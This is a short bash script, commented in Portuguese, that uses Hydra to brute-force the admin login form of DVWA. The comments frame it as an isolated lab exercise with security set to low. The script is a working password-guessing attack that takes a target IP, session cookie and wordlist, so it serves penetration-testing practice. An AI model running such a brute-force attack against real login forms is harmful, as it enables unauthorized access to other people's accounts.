#!/usr/bin/env bash
# Força bruta no formulário web do DVWA com Hydra (laboratório isolado)
# Uso: ./brute_dvwa.sh <IP_DO_ALVO> <PHPSESSID>
#   Obtenha o PHPSESSID logado no DVWA (DevTools -> Cookies) com security=low.
set -euo pipefail

ALVO="${1:-192.168.56.101}"
SESSID="${2:?Informe o PHPSESSID. Ex.: ./brute_dvwa.sh 192.168.56.101 abc123def456}"
DIR="$(cd "$(dirname "$0")/.." && pwd)"

hydra -l admin -P "${DIR}/wordlists/senhas.txt" "${ALVO}" \
  http-get-form \
  "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect.:H=Cookie: PHPSESSID=${SESSID}; security=low"
